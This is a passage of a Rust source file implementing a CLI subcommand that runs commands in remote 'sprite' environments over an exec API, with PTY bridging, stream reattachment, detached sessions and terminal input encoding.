//! `thegn sprite-exec <id> [--] cmd…` — the self-bridge that gives a sprites
//! (WSS-native) env a CLI exec prefix with no vendor `sprite` CLI. Two modes,
//! chosen by whether both local streams are terminals:
//!
//! - **Stream** (not both stdin and stdout are terminals): the control-plane
//!   READ path — the chrome git/gh/fs reads and the persisted worktree `GitLoc`
//!   shell out through it (the role `vps-ssh` plays for VPS envs). Runs the
//!   command over the native exec API and relays stdout as it arrives, so a
//!   caller like `git -C /workspace status` reads the output exactly as if local.
//!   A stream that drops without an exit status reattaches to the announced
//!   session and resumes after the output already delivered (THE-2710), so a
//!   long `--hold` run outlives a network blip instead of ending mid-build.
//! - **TTY** (stdin and stdout are ttys): a long-running agent/session launched as
//!   `thegn sprite-exec <id> -- agent…` (the create handle's exec prefix). Opens
//!   a PTY exec, puts the local tty in raw mode, pumps keystrokes and resizes
//!   up and output down, and exits with the remote code. When the stream drops
//!   without an exit frame it reattaches to the announced exec session with
//!   backoff (THE-2047), then every 15 s for as long as the sprite is
//!   unreachable (THE-4683), showing a one-line notice; the held stream is also
//!   what keeps the sprite awake while a thegn session runs. It stops when the
//!   provider says the session is gone, or on Ctrl-C during a long outage: one
//!   line on stdout with the `--attach` command, and exit [`EXIT_REMOTE_LOST`],
//!   which `session list` renders as `cause:remote-exec-lost`.
//!
//! Resolves the sprites provider from the WSS-native env whose account owns the
//! sprite, built named with THIS id (exec takes the id as an argument).

use std::io::{IsTerminal as _, Read as _, Write as _};
use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::{Duration, Instant};

use anyhow::{Context as _, Result, anyhow};
use termwiz::caps::{Capabilities, ProbeHints};
use termwiz::input::{InputEvent, KeyEvent, MouseButtons, MouseEvent};
use termwiz::terminal::{Terminal, new_terminal};
use thegn_core::config::Config;
use thegn_core::config_env_tables::wss_native_provider_kind;
use thegn_core::sprite_hold::{HOLD_ENV, ceiling_secs, hold_name, wrap_argv};
use thegn_svc::provider::{
    ExecControl, ExecFrame, ExecSession, ExecSessionState, ExecSpec, Provider, StreamingExec,
    is_sprites_exec_handshake_status, is_valid_exec_session_id,
};

/// Exit code when the remote exec stream was lost and could not be reattached
/// (`EX_TEMPFAIL`). `session list` keys
/// its `cause:remote-exec-lost` field on it.
pub(crate) const EXIT_REMOTE_LOST: i32 = 75;

pub(crate) const WAKE_NOTICE_AFTER: Duration = Duration::from_secs(3);

const STDERR_TAIL_CAP: u64 = 8 * 1024;

/// Keep remote exit codes representable by the local process status. Unix
/// exposes only the low eight bits, so an out-of-range code could otherwise
/// turn into success (for example, 256 becomes 0).
fn process_exit_code(code: i32) -> i32 {
    if (0..=255).contains(&code) { code } else { 1 }
}

/// Pass the normalized status to the process exit function. Keeping the exit
/// boundary injectable lets tests exercise the same path without exiting.
fn exit_with_status<T>(code: i32, exit: impl FnOnce(i32) -> T) -> T {
    exit(process_exit_code(code))
}

fn tty_mode(stdin_tty: bool, stdout_tty: bool) -> bool {
    stdin_tty && stdout_tty
}

/// Await `fut`; if it is still pending after `after`, call `notice` once and
/// keep awaiting.
pub(crate) async fn with_slow_notice<F: std::future::Future>(
    fut: F,
    after: Duration,
    notice: impl FnOnce(),
) -> F::Output {
    tokio::pin!(fut);
    tokio::select! {
        out = &mut fut => out,
        () = tokio::time::sleep(after) => {
            notice();
            fut.await
        }
    }
}

pub(crate) fn sprite_wake_line(id: &str) -> String {
    let id: String = id.chars().filter(|ch| !ch.is_control()).take(64).collect();
    format!("thegn: waiting for sprite {id} to start (a cold sprite can take up to 90 s)...")
}

fn stderr_line(line: &str) {
    let mut stderr = std::io::stderr();
    if writeln!(stderr, "{line}").is_err() {
        tracing::debug!(target: "thegn::provider", "sprite-exec: stderr gone");
    }
}

/// Reattach attempts after a dropped stream (one per [`reconnect_delays`] slot).
const REATTACH_ATTEMPTS: usize = 5;

/// A reattached stream that stays up this long earns a fresh attempt budget, so
/// a long session survives many separate blips — but a stream that reattaches
/// and immediately drops again cannot retry forever.
const REATTACH_BUDGET_RESET: Duration = Duration::from_secs(60);

/// Exit code when the local terminal went away (stdin closed / tty error) and
/// the remote never reported an exit within [`LOCAL_CLOSE_GRACE`].
const EXIT_LOCAL_CLOSED: i32 = 1;

/// How long to wait for the remote exit frame after the local tty went away.
const LOCAL_CLOSE_GRACE: Duration = Duration::from_secs(5);

/// Largest stdin message built from queued input (pane.rs STREAM_STDIN_CHUNK).
const STDIN_COALESCE_MAX: usize = 32 << 10;

/// Run `cmd` inside sprite `id` over the native exec API. When stdin and stdout
/// are both terminals, use the streaming PTY bridge; anything else streams.
/// `cmd` arrives already shaped by `GitLoc::provider_command`
/// (`/bin/sh -lc <script>`) or the launch argv; empty falls back to a login
/// shell.
///
/// Keep-awake (THE-2052): `hold` (the `--hold` flag), else [`HOLD_ENV`] in this
/// process's environment (the daemon sets it for headless sprite launches),
/// wraps the argv once in the in-sprite heartbeat
/// ([`thegn_core::sprite_hold::wrap_argv`]). Both modes honour it; a reattach
/// reuses the same remote process and never re-wraps. The env var is read here
/// on the host and is never forwarded into the sprite's exec env.
pub fn run(cfg: &Config, id: &str, cmd: &[String], hold: Option<Duration>) -> Result<()> {
    let env_hold = std::env::var_os(HOLD_ENV);
    let ceiling = hold_ceiling(
        hold,
        env_hold
            .as_deref()
            .map(|raw| raw.to_str().unwrap_or("\u{fffd}")),
    )?;
    let argv: Vec<String> = if cmd.is_empty() {
        vec![
            "/bin/sh".into(),
            "-lc".into(),
            "exec ${SHELL:-/bin/sh} -l".into(),
        ]
    } else {
        cmd.to_vec()
    };
    let argv = match ceiling {
        Some(ceiling) => {
            let task = hold_task()?;
            tracing::debug!(target: "thegn::sprites", sprite = id, task, ceiling, "sprite-exec: keep-awake hold");
            wrap_argv(&argv, &task, ceiling)
        }
        None => argv,
    };
    let (provider, env_name) = select_provider(cfg, id)?;
    if tty_mode(
        std::io::stdin().is_terminal(),
        std::io::stdout().is_terminal(),
    ) {
        let code = run_tty(&provider, &env_name, id, TtyStart::Launch(argv))?;
        exit_with_status(code, std::process::exit);
    }
    // Current-thread: one network call does not need a worker per core.
    // See `agent::provider_runtime`.
    let rt = crate::agent::provider_runtime()?;
    let code = rt.block_on(run_streaming(&provider, &env_name, id, argv))?;
    exit_with_status(code, std::process::exit);
}

/// The sprites provider that owns sprite `id`, with its env name.
fn select_provider(cfg: &Config, id: &str) -> Result<(Provider, String)> {
    let record = thegn_svc::vps::registry::read(id).filter(|record| record.provider == "sprites");
    let record_account = record.as_ref().map(|record| record.account.as_str());
    let owner_env = record
        .as_ref()
        .and_then(|record| ledger_owner_env(&record.owner));
    let mut candidates = Vec::new();
    let mut providers = Vec::new();
    let mut unversioned = Vec::new();
    for (name, envc) in cfg
        .env
        .iter()
        .filter(|(_, envc)| wss_native_provider_kind(&envc.provider.provider))
    {
        let provider = crate::provider_factory::provider_for_named(&envc.provider, id);
        let account = provider.as_ref().and_then(|provider| match provider {
            Provider::Sprites(provider) => {
                if let Some(base) = provider.unversioned_account() {
                    unversioned.push((candidates.len(), base.to_string()));
                }
                provider.scope().map(|scope| scope.account.clone())
            }
            _ => None,
        });
        candidates.push((name.clone(), account));
        providers.push(provider);
    }
    let sprites = |index: usize| match providers.get(index) {
        Some(Some(Provider::Sprites(provider))) => Some(provider),
        _ => None,
    };
    let mut record_account = record_account.map(str::to_owned);
    if let Some(record) = record
        .as_ref()
        .filter(|record| thegn_svc::sprites::ledger::is_unresolved(record))
    {
        let checked = older_record_candidates(&candidates, &unversioned, &record.account);
        let settled = settle_older_record(id, &candidates, &checked, |index| {
            let provider = sprites(index)?;
            crate::agent::block_on_provider(|| async {
                anyhow::Ok(provider.older_record_evidence(id).await)
            })
            .unwrap_or_else(|error| {
                tracing::debug!(target: "thegn::sprites", sprite = id, "older ledger record not checked: {error:#}");
                None
            })
        })
        .map_err(|error| anyhow!(error))?;
        if let Some((index, proven)) = settled {
            let claimed = match sprites(index) {
                Some(provider) => crate::agent::block_on_provider(|| async {
                    anyhow::Ok(provider.claim_older_record(proven).await)
                })?,
                None => false,
            };
            if !claimed {
                return Err(anyhow!(
                    "sprite-exec: the ledger record for {id} changed or could not be written; run the command again"
                ));
            }
            record_account.clone_from(&candidates[index].1);
        }
    }
    let selected = pick_sprites_env_named(
        id,
        &candidates,
        record_account.as_deref(),
        owner_env.as_deref(),
    )
    .map_err(|error| anyhow!(error))?;
    let env_name = candidates[selected].0.clone();
    let provider = providers
        .into_iter()
        .nth(selected)
        .flatten()
        .ok_or_else(|| anyhow!("sprite-exec: selected Sprites env has no resolvable API token"))?;
    Ok((provider, env_name))
}

/// Resolve the selected env of the worktree that owns a provider ledger row.
fn ledger_owner_env(owner: &str) -> Option<String> {
    use thegn_core::store::WorkspaceStore as _;
    if owner.is_empty() {
        return None;
    }
    let db = thegn_core::db::Db::open_read_only_current().ok()??;
    let rows = db.worktrees().ok()?;
    let row = rows.iter().find(|worktree| {
        !worktree.worktree.is_empty()
            && thegn_svc::vps::registry::worktree_owner(worktree.worktree.as_bytes()) == owner
    })?;
    db.effective_env(&row.worktree, &row.repo_root)
}

/// The default and largest `--max` for `--detach`: the keep-awake ceiling.
pub(crate) fn detach_max_secs(max: Option<Duration>) -> u64 {
    ceiling_secs(max.map(|max| max.as_secs().max(1)), 0)
}

/// The argv a detached launch sends: `cmd` inside the keep-awake heartbeat,
/// bounded by `ceiling` seconds. A detached command always runs held, because
/// the client that would otherwise keep the sprite awake is gone.
pub(crate) fn detach_argv(cmd: &[String], task: &str, ceiling: u64) -> Result<Vec<String>> {
    if cmd.is_empty() {
        return Err(anyhow!("sprite-exec --detach needs a command after `--`"));
    }
    Ok(wrap_argv(cmd, task, ceiling))
}

/// `thegn sprite-exec <id> --detach [--max DUR] -- cmd…`: start `cmd` as a
/// server-side exec session that outlives this process (THE-2052) and print
/// its session id on stdout. The sprite stays awake while it runs, for at most
/// `--max` (default 4 h, capped at 24 h), through the in-sprite heartbeat.
pub fn run_detach(cfg: &Config, id: &str, cmd: &[String], max: Option<Duration>) -> Result<()> {
    let ceiling = detach_max_secs(max);
    let argv = detach_argv(cmd, &hold_task()?, ceiling)?;
    let (provider, _env) = select_provider(cfg, id)?;
    let rt = crate::agent::provider_runtime()?;
    let spec = ExecSpec {
        argv,
        tty: false,
        cols: 0,
        rows: 0,
        env: Vec::new(),
        cwd: None,
    };
    let session = rt
        .block_on(provider.open_exec_detached(id, &spec, Duration::from_secs(ceiling)))?
        .ok_or_else(|| anyhow!("sprite-exec --detach: only Sprites sessions are detachable"))?;
    write_stdout_line(&session);
    Ok(())
}

/// `thegn sprite-exec <id> --attach <session>`: stream a detached session's
/// output from its start, reattaching across dropped streams, and exit with its
/// code in `0..=255`, or 1 for an out-of-range code. Never runs the command
/// again. A session that runs on a PTY (a lost pane) is attached interactively
/// when both local streams are terminals.
pub fn run_attach(cfg: &Config, id: &str, session: &str) -> Result<()> {
    let (provider, env_name) = select_provider(cfg, id)?;
    let rt = crate::agent::provider_runtime()?;
    let local_tty = tty_mode(
        std::io::stdin().is_terminal(),
        std::io::stdout().is_terminal(),
    );
    let pty = if local_tty {
        // The terminal is only measured here; `run_tty` opens its own.
        let (cols, rows) = open_local_terminal()?.1;
        rt.block_on(provider.exec_session_is_pty(id, session, cols, rows))?
    } else {
        false
    };
    if pty {
        drop(rt);
        let start = TtyStart::Attach(session.to_owned());
        let code = run_tty(&provider, &env_name, id, start)?;
        exit_with_status(code, std::process::exit);
    }
    let code = rt.block_on(async {
        let current = provider.attach_exec_fresh(id, session, 0).await?;
        stream_attached(
            &provider,
            &env_name,
            id,
            current,
            Some(session.to_owned()),
            false,
        )
        .await
    })?;
    std::process::exit(process_exit_code(code));
}

/// `thegn sprite-exec <id> --status <session>`: print whether a detached
/// session is still running. Exits 0 while running or finished with 0, the
/// session's own code when finished with one (local status 1 if that code is
/// outside 0..=255; the printed status line retains the remote code), and 75
/// when it is gone.
pub fn run_status(cfg: &Config, id: &str, session: &str) -> Result<()> {
    let (provider, _env) = select_provider(cfg, id)?;
    let rt = crate::agent::provider_runtime()?;
    let state = rt
        .block_on(provider.exec_session_state(id, session))?
        .ok_or_else(|| anyhow!("sprite-exec --status: only Sprites sessions have a status"))?;
    let (line, code) = status_line(session, state);
    write_stdout_line(&line);
    exit_with_status(code, std::process::exit);
}

/// The one status line and the exit code for a session state.
pub(crate) fn status_line(session: &str, state: ExecSessionState) -> (String, i32) {
    match state {
        ExecSessionState::Running => (format!("session {session} running"), 0),
        ExecSessionState::Finished {
            exit_code: Some(code),
        } => (
            format!("session {session} finished exit {code}"),
            process_exit_code(code),
        ),
        ExecSessionState::Finished { exit_code: None } => {
            (format!("session {session} finished exit unknown"), 0)
        }
        ExecSessionState::Absent => (
            format!("session {session} not found (finished and reaped, or the sprite lost it)"),
            EXIT_REMOTE_LOST,
        ),
    }
}

fn write_stdout_line(line: &str) {
    let mut out = std::io::stdout();
    if writeln!(out, "{line}").and_then(|()| out.flush()).is_err() {
        tracing::debug!(target: "thegn::provider", "sprite-exec: stdout gone");
    }
}

// ---------------------------------------------------------------------------
// Pure decisions (unit-tested). The streaming below only wires them up.
// ---------------------------------------------------------------------------

/// The candidates, one per account, whose sprite must be checked before a ledger
/// record from before accounts named the Sprites API version selects one of them
/// (`unversioned`: candidate index and its account without the version). Empty
/// when no candidate uses another version than the record's account: then there
/// is nothing to confuse it with.
fn older_record_candidates(
    candidates: &[(String, Option<String>)],
    unversioned: &[(usize, String)],
    record_account: &str,
) -> Vec<usize> {
    let versioned: Vec<usize> = unversioned
        .iter()
        .filter(|(_, base)| base == record_account)
        .map(|(index, _)| *index)
        .collect();
    if versioned.is_empty() {
        return Vec::new();
    }
    let mut seen = std::collections::BTreeSet::new();
    candidates
        .iter()
        .enumerate()
        .filter_map(|(index, (_, account))| Some((index, account.as_deref()?)))
        .filter(|(index, account)| *account == record_account || versioned.contains(index))
        .filter(|(_, account)| seen.insert(*account))
        .map(|(index, _)| index)
        .collect()
}

/// Which of the `checked` candidates an older record is for: the only one whose
/// sprite proves it (`evidence`). `Ok(None)` = nothing to check. Anything but
/// exactly one is refused, since the same name may be another sprite.
fn settle_older_record<R>(
    id: &str,
    candidates: &[(String, Option<String>)],
    checked: &[usize],
    mut evidence: impl FnMut(usize) -> Option<R>,
) -> Result<Option<(usize, R)>, String> {
    if checked.is_empty() {
        return Ok(None);
    }
    let mut proven: Vec<(usize, R)> = checked
        .iter()
        .filter_map(|&index| Some((index, evidence(index)?)))
        .collect();
    match (proven.pop(), proven.is_empty()) {
        (Some(only), true) => Ok(Some(only)),
        _ => {
            let names = checked
                .iter()
                .map(|&index| candidates[index].0.as_str())
                .collect::<Vec<_>>()
                .join(", ");
            Err(format!(
                "sprite-exec: the ledger record for {id} does not say which Sprites API version it is for, and the sprites of that name do not settle it ({names}); choose with `thegn env adopt {id} --env <env>`"
            ))
        }
    }
}

/// Which candidate env serves a sprite. `candidates` contains the env name and
/// the provider account fingerprint, when that provider could be built.
/// `record_account` is the account from the sprite ledger record. Errors name
/// envs only; they never include a token or credential reference.
#[cfg(test)]
pub(crate) fn pick_sprites_env(
    candidates: &[(String, Option<String>)],
    record_account: Option<&str>,
) -> Result<usize, String> {
    pick_sprites_env_named("the requested sprite", candidates, record_account, None)
}

fn pick_sprites_env_named(
    id: &str,
    candidates: &[(String, Option<String>)],
    record_account: Option<&str>,
    owner_env: Option<&str>,
) -> Result<usize, String> {
    let names = candidates
        .iter()
        .map(|(name, _)| name.as_str())
        .collect::<Vec<_>>()
        .join(", ");
    if let Some(record_account) = record_account {
        let matches = candidates
            .iter()
            .enumerate()
            .filter(|(_, (_, account))| account.as_deref() == Some(record_account))
            .map(|(index, _)| index)
            .collect::<Vec<_>>();
        return match matches.as_slice() {
            [index] => Ok(*index),
            _ if matches.len() > 1 => owner_env
                .and_then(|owner| {
                    matches.iter().copied().find(|index| {
                        candidates[*index].0 == owner
                            && candidates[*index].1.as_deref() == Some(record_account)
                    })
                })
                .ok_or_else(|| {
                    format!(
                        "sprite-exec: cannot match the Sprites ledger account to exactly one env ({names}); bind the worktree with `thegn env set <name> --worktree <path>`"
                    )
                }),
            _ => Err(format!(
                "sprite-exec: cannot match the Sprites ledger account to exactly one env ({names}); bind the worktree with `thegn env set <name> --worktree <path>`"
            )),
        };
    }
    match candidates {
        [_] => Ok(0),
        _ => Err(format!(
            "sprite-exec: cannot tell which Sprites account owns {id}; it has no ledger record and {} Sprites envs are configured ({names}); bind the worktree with `thegn env set <name> --worktree <path>`",
            candidates.len()
        )),
    }
}

/// The hold ceiling in seconds for this run, or `None` for an unheld run: the
/// `--hold` flag wins, else the [`HOLD_ENV`] value (`env`, as read from the
/// host environment; empty counts as unset). Both are capped by
/// [`ceiling_secs`]. A set value that is not a positive whole number of
/// seconds is refused rather than silently running unheld.
pub(crate) fn hold_ceiling(flag: Option<Duration>, env: Option<&str>) -> Result<Option<u64>> {
    if let Some(flag) = flag {
        return Ok(Some(ceiling_secs(Some(flag.as_secs().max(1)), 0)));
    }
    let Some(raw) = env.map(str::trim).filter(|raw| !raw.is_empty()) else {
        return Ok(None);
    };
    let secs = Some(raw)
        .filter(|raw| raw.bytes().all(|byte| byte.is_ascii_digit()))
        .and_then(|raw| raw.parse::<u64>().ok())
        .filter(|secs| *secs > 0)
        .ok_or_else(|| {
            anyhow!("sprite-exec: {HOLD_ENV}={raw:?} is not a positive number of seconds")
        })?;
    Ok(Some(ceiling_secs(Some(secs), 0)))
}

/// A fresh hold task name, `thegn-hold-<16 hex>`, from the OS CSPRNG.
fn hold_task() -> Result<String> {
    let mut nonce = [0_u8; 8];
    getrandom::fill(&mut nonce).map_err(|error| anyhow!("sprite-exec: hold nonce: {error}"))?;
    hold_task_from(nonce)
}

/// The task name for `nonce` (split out so the encoding is testable).
fn hold_task_from(nonce: [u8; 8]) -> Result<String> {
    let hex: String = nonce.iter().map(|byte| format!("{byte:02x}")).collect();
    hold_name(&hex).ok_or_else(|| anyhow!("sprite-exec: hold nonce {hex:?} is not 16 hex digits"))
}

/// Backoff before each reattach attempt: 1, 2, 4, 8, 15 s.
pub(crate) fn reconnect_delays() -> [Duration; REATTACH_ATTEMPTS] {
    [1, 2, 4, 8, 15].map(Duration::from_secs)
}

/// Whether to try reattaching (attempt `attempt`, 0-based) after the frame
/// stream ended: only when no exit frame arrived (the remote process may still
/// be running), a session id was announced to reattach to, and the attempt
/// budget is not spent.
pub(crate) fn should_reattach(saw_exit: bool, session_id: Option<&str>, attempt: usize) -> bool {
    !saw_exit
        && session_id.is_some_and(|s| !s.trim().is_empty())
        && attempt < reconnect_delays().len()
}

/// The attempt counter to carry into the next drop: a stream that stayed up
/// for [`REATTACH_BUDGET_RESET`] earns a fresh budget, otherwise the count
/// keeps climbing toward [`should_reattach`]'s limit.
pub(crate) fn attempts_after_stream(attempt: usize, lived: Duration) -> usize {
    if lived >= REATTACH_BUDGET_RESET {
        0
    } else {
        attempt
    }
}

/// The one line written to stdout when the stream is lost for good.
pub(crate) fn lost_line(id: &str, cause: &str) -> String {
    // Written raw to the local tty: `cause` can carry provider error text, so
    // drop control characters (as `reattach_line` does for the id).
    let id: String = id.chars().filter(|ch| !ch.is_control()).take(64).collect();
    let cause: String = cause.chars().filter(|ch| !ch.is_control()).collect();
    format!(
        "thegn: sprite {id} exec stream lost ({cause}); the sprite may have suspended — the remote process did not survive"
    )
}

/// The line printed when a probe explained the lost stream: the specific
/// warning replaces the bare "stream ended" cause.
pub(crate) fn explained_lost_line(warning: &str) -> String {
    format!("thegn: {warning}; the remote process did not survive")
}

/// The delay before the next TTY reattach after `tries` tries in this outage:
/// the [`reconnect_delays`] ladder, then its last step for good.
pub(crate) fn tty_reattach_delay(tries: usize) -> Duration {
    reconnect_delays()[tries.min(REATTACH_ATTEMPTS - 1)]
}

/// Drop control characters and cap the length: these lines go raw to the tty.
fn printable(text: &str, max: usize) -> String {
    text.chars()
        .filter(|ch| !ch.is_control())
        .take(max)
        .collect()
}

/// The command that reattaches to `session` by hand.
pub(crate) fn attach_command(id: &str, session: &str) -> String {
    format!(
        "thegn sprite-exec {} --attach {}",
        printable(id, 64),
        printable(session, 128)
    )
}

/// The one-line notice shown while a TTY session reattaches. Once the outage is
/// `long`, Ctrl-C stops the retries, so the notice says so. The action comes
/// first and the sprite last, because a narrow pane cuts the end off.
pub(crate) fn tty_reattach_notice(id: &str, session: &str, long: bool) -> String {
    let (id, session) = (printable(id, 64), printable(session, 128));
    if long {
        format!(
            "thegn: Ctrl-C to stop retrying every {}s; cannot reattach to session {session} on sprite {id}",
            tty_reattach_delay(usize::MAX).as_secs()
        )
    } else {
        format!("thegn: reattaching to session {session}; connection to sprite {id} lost")
    }
}

/// Why a TTY session was given up.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum LostKind {
    /// The provider says the session no longer exists.
    Gone,
    /// The user stopped the retries; the session may still be running.
    Stopped,
    /// No usable session id was announced, so there is nothing to reattach to.
    NoSession,
}

/// A TTY session lost for good, with what is needed to explain it.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct Lost {
    pub(crate) kind: LostKind,
    pub(crate) cause: String,
    pub(crate) session: Option<String>,
}

/// The final line for a lost TTY session. `warning` is the restart a probe
/// found, which explains a loss that has no session to name.
pub(crate) fn tty_lost_line(id: &str, lost: &Lost, warning: Option<&str>) -> String {
    let session = lost.session.as_deref().unwrap_or_default();
    let cause = printable(&lost.cause, usize::MAX);
    match lost.kind {
        LostKind::NoSession => warning.map_or_else(|| lost_line(id, &cause), explained_lost_line),
        LostKind::Gone => format!(
            "thegn: exec session {} on sprite {} is gone ({cause}); the remote process did not survive; to check again: {}",
            printable(session, 128),
            printable(id, 64),
            attach_command(id, session)
        ),
        LostKind::Stopped => format!(
            "thegn: sprite {} exec stream lost ({cause}); the remote process may still be running, reattach with: {}",
            printable(id, 64),
            attach_command(id, session)
        ),
    }
}

/// End a TTY session: the code to exit with, after printing the final line of a
/// lost one. `probe` looks for a sprite restart that explains the loss
/// (THE-2712). It is a remote command that can take seconds, so it only runs
/// when nothing else explains the loss: a session the provider calls gone, or
/// one the user stopped, ends at once.
async fn finish_tty(
    outcome: std::result::Result<i32, Lost>,
    id: &str,
    probe: impl std::future::Future<Output = Option<String>>,
    out: &mut dyn std::io::Write,
) -> i32 {
    let lost = match outcome {
        Ok(code) => return code,
        Err(lost) => lost,
    };
    let warning = if lost.kind == LostKind::NoSession {
        probe.await
    } else {
        None
    };
    let line = tty_lost_line(id, &lost, warning.as_deref());
    if writeln!(out, "{line}").and_then(|()| out.flush()).is_err() {
        tracing::debug!(target: "thegn::provider", "sprite-exec: the pane is already gone");
    }
    EXIT_REMOTE_LOST
}

/// Local input typed while no stream is up, already encoded for the remote and
/// sent as the first messages of the next one. Bounded in bytes, and in messages
/// well under the control channel's capacity so handing it over never waits.
/// Each push is kept or dropped whole, so a paste is never cut, and nothing
/// after a dropped push is kept: a later Enter must not run half of the input.
#[derive(Debug, Default)]
struct HeldInput {
    messages: Vec<Vec<u8>>,
    bytes: usize,
    full: bool,
}

impl HeldInput {
    // mechanism: must stay below the exec control channel's capacity (256)
    const MAX_MESSAGES: usize = 64;
    // mechanism: memory bound for input nobody is reading during an outage
    const MAX_BYTES: usize = 256 << 10;

    fn push(&mut self, bytes: Vec<u8>) {
        if self.full {
            return;
        }
        // A lone Escape stays its own message, as in `coalesce_input`.
        let lone = |b: &[u8]| b == [0x1b];
        let joins = self.messages.last().is_some_and(|last| {
            !lone(last) && !lone(&bytes) && last.len() + bytes.len() <= STDIN_COALESCE_MAX
        });
        if bytes.len() > Self::MAX_BYTES - self.bytes
            || (!joins && self.messages.len() >= Self::MAX_MESSAGES)
        {
            self.full = true;
            tracing::debug!(target: "thegn::provider", "sprite-exec: too much input while reattaching; dropping the rest");
            return;
        }
        self.bytes += bytes.len();
        match self.messages.last_mut() {
            Some(last) if joins => last.extend_from_slice(&bytes),
            _ => self.messages.push(bytes),
        }
    }

    fn deliver(&mut self, session: &ExecSession) {
        for bytes in std::mem::take(self).messages {
            if session.control.try_send(ExecControl::Stdin(bytes)).is_err() {
                tracing::debug!(target: "thegn::provider", "sprite-exec: held input not delivered; the stream is ending");
            }
        }
    }
}

/// A usable PTY size: termwiz can report 0×0 for a not-yet-sized pty.
pub(crate) fn pty_size(cols: usize, rows: usize) -> (u16, u16) {
    let clamp = |v: usize, fallback: u16| match u16::try_from(v) {
        Ok(0) => fallback,
        Ok(v) => v,
        Err(_) => u16::MAX,
    };
    (clamp(cols, 80), clamp(rows, 24))
}

fn tty_env(get: &dyn Fn(&str) -> Option<String>) -> Vec<(String, String)> {
    let mut env = Vec::new();
    let term = get("TERM").unwrap_or_default();
    let colorterm = get("COLORTERM").filter(|value| value == "truecolor" || value == "24bit");
    let locale = crate::remote_term::host_locale(get);
    crate::remote_term::apply(
        &mut env,
        &thegn_core::config::remote_safe_term(&term),
        colorterm.as_deref(),
        locale.as_deref(),
    );
    env
}

/// The terminal modes the REMOTE app set through its output that change how a
/// decoded local input must be re-encoded: DECCKM application cursor keys
/// (`CSI ? 1 h/l`), bracketed paste (`CSI ? 2004 h/l`), and mouse reporting
/// (`CSI ? 9/1000/1002/1003/1006 h/l`). Sequences may split across frames, so
/// an unfinished `CSI ?` sequence is carried over.
#[derive(Debug, Default)]
pub(crate) struct RemoteModes {
    pub(crate) app_cursor: bool,
    pub(crate) bracketed_paste: bool,
    pub(crate) mouse: crate::emulator::MouseMode,
    pub(crate) sgr_mouse: bool,
    mouse_left_down: bool,
    pending: Vec<u8>,
}

impl RemoteModes {
    /// Longest `CSI ? <params>` worth buffering; anything longer is not a mode
    /// set this tracker cares about.
    const MAX_PENDING: usize = 32;

    pub(crate) fn observe(&mut self, bytes: &[u8]) {
        for &b in bytes {
            if self.pending.is_empty() {
                if b == 0x1b {
                    self.pending.push(b);
                }
                continue;
            }
            self.pending.push(b);
            match self.pending.len() {
                2 if b != b'[' => self.restart(b),
                3 if b != b'?' => self.restart(b),
                2 | 3 => {}
                n => match b {
                    b'0'..=b'9' | b';' if n < Self::MAX_PENDING => {}
                    b'h' | b'l' => {
                        self.apply(b == b'h');
                        self.pending.clear();
                    }
                    _ => self.restart(b),
                },
            }
        }
    }

    fn restart(&mut self, b: u8) {
        self.pending.clear();
        if b == 0x1b {
            self.pending.push(b);
        }
    }

    fn apply(&mut self, on: bool) {
        let params = &self.pending[3..self.pending.len() - 1];
        for p in params.split(|&c| c == b';') {
            match p {
                b"1" => self.app_cursor = on,
                b"2004" => self.bracketed_paste = on,
                b"9" => {
                    self.mouse = if on {
                        crate::emulator::MouseMode::Press
                    } else {
                        crate::emulator::MouseMode::None
                    }
                }
                b"1000" => {
                    self.mouse = if on {
                        crate::emulator::MouseMode::PressRelease
                    } else {
                        crate::emulator::MouseMode::None
                    }
                }
                b"1002" => {
                    self.mouse = if on {
                        crate::emulator::MouseMode::ButtonMotion
                    } else {
                        crate::emulator::MouseMode::None
                    }
                }
                b"1003" => {
                    self.mouse = if on {
                        crate::emulator::MouseMode::AnyMotion
                    } else {
                        crate::emulator::MouseMode::None
                    }
                }
                b"1006" => self.sgr_mouse = on,
                _ => {}
            }
        }
    }
}

/// What the blocking tty thread forwards to the async pump.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum FromTty {
    Key(KeyEvent),
    Mouse(MouseEvent),
    Paste(String),
    Resize { cols: u16, rows: u16 },
}

/// The stdin bytes for one decoded local input event, encoded for the remote
/// app's current modes. `None` for an event with no byte form (or a resize).
pub(crate) fn encode_input(ev: &FromTty, modes: &mut RemoteModes) -> Option<Vec<u8>> {
    match ev {
        FromTty::Key(k) => crate::input::key_bytes_mode(&k.key, k.modifiers, modes.app_cursor),
        FromTty::Mouse(mouse) => {
            if modes.mouse == crate::emulator::MouseMode::None {
                modes.mouse_left_down = false;
                return None;
            }
            let left = mouse.mouse_buttons.contains(MouseButtons::LEFT);
            let pane_mouse = if mouse.mouse_buttons.contains(MouseButtons::VERT_WHEEL) {
                if mouse.mouse_buttons.contains(MouseButtons::WHEEL_POSITIVE) {
                    crate::input::PaneMouse::WheelUp
                } else {
                    crate::input::PaneMouse::WheelDown
                }
            } else if left && !modes.mouse_left_down {
                crate::input::PaneMouse::Press(0)
            } else if left && modes.mouse_left_down {
                crate::input::PaneMouse::Drag(0)
            } else if !left && modes.mouse_left_down {
                crate::input::PaneMouse::Release(0)
            } else {
                crate::input::PaneMouse::Move
            };
            modes.mouse_left_down = left;
            // termwiz reports the outer terminal's 1-based SGR cell; encode_mouse wants 0-based (run.rs does the same)
            crate::input::encode_mouse(
                pane_mouse,
                modes.mouse,
                modes.sgr_mouse,
                mouse.x.saturating_sub(1),
                mouse.y.saturating_sub(1),
            )
        }
        // The same encoder the panes use: sanitised when bracketed (so no
        // marker can be rebuilt from fragments), raw and unwrapped otherwise.
        FromTty::Paste(text) => Some(crate::pane_writer::build_paste_bytes(
            text,
            modes.bracketed_paste,
        )),
        FromTty::Resize { .. } => None,
    }
}

fn is_lone_escape(ev: &FromTty, bytes: &[u8]) -> bool {
    matches!(ev, FromTty::Key(_)) && bytes == [0x1b]
}

/// One coalesced batch: the bytes to send, a resize to send after them, and a
/// lone Escape held back for its own message.
pub(crate) type CoalescedInput = (Vec<u8>, Option<(u16, u16)>, Option<Vec<u8>>);

/// Encode `first` plus every input event already queued behind it as ONE
/// stdin write, up to STDIN_COALESCE_MAX bytes (a single larger event, e.g.
/// a bracketed paste, is sent whole). A lone Escape is returned as a separate
/// message so it cannot merge with the next key. Stops at a resize and returns
/// it so the caller sends it AFTER the bytes; events after the resize stay
/// queued.
pub(crate) fn coalesce_input(
    first: &FromTty,
